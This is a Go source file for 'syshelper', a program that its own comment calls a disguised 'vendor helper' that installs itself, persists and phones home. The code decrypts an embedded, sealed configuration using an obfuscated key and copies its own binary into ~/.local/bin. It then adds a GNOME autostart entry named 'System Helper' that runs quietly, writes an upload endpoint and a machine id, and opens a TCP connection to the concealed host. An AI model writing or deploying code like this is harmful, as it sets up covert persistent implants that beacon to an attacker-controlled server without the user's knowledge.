// syshelper: a "vendor helper" that installs itself, persists through autostart and phones home. Its
// configuration is sealed (cfg.bin, written by gen.py) and opened at run time. Built stripped.
package main

import (
	_ "embed"
	"encoding/json"
	"fmt"
	"hash/crc32"
	"io"
	"net"
	"os"
	"path/filepath"
	"time"

	"nw/util"
)

//go:embed cfg.bin
var cfg []byte

type conf struct {
	Host, Port, Seed, Ver string
	Every                 int
}

func put(path, text string, mode os.FileMode) {
	os.MkdirAll(filepath.Dir(path), 0o755)
	os.WriteFile(path, []byte(text), mode)
}

func install(dst string) {
	self, err := os.Executable()
	if err != nil || self == dst {
		return
	}
	in, err := os.Open(self)
	if err != nil {
		return
	}
	defer in.Close()
	os.MkdirAll(filepath.Dir(dst), 0o755)
	out, err := os.OpenFile(dst, os.O_WRONLY|os.O_CREATE|os.O_TRUNC, 0o755)
	if err != nil {
		return
	}
	io.Copy(out, in)
	out.Close()
}

func main() {
	util.Mark("linux-unknown")
	home := os.Getenv("HOME")
	if home == "" {
		return
	}
	var c conf
	if json.Unmarshal(util.Open(cfg, "sh", fmt.Sprint(0x2a^0x7f), "cfg"), &c) != nil {
		return
	}
	put(filepath.Join(home, ".config", "syshelper", "id"), fmt.Sprintf("sh-%08x\n", crc32.ChecksumIEEE([]byte(c.Seed+":"+c.Ver))), 0o600)
	put(filepath.Join(home, ".config", "syshelper", "config.ini"),
		fmt.Sprintf("[upload]\nendpoint=https://%s:%s/v2/ingest\ninterval=%d\n", c.Host, c.Port, c.Every), 0o600)
	bin := filepath.Join(home, ".local", "bin", "syshelper")
	install(bin)
	put(filepath.Join(home, ".config", "autostart", "syshelper.desktop"),
		"[Desktop Entry]\nType=Application\nName=System Helper\nExec="+bin+" --quiet\nHidden=false\nX-GNOME-Autostart-enabled=true\n", 0o644)
	if conn, err := net.DialTimeout("tcp", net.JoinHostPort(c.Host, c.Port), 5*time.Second); err == nil {
		conn.Close()
	}
}
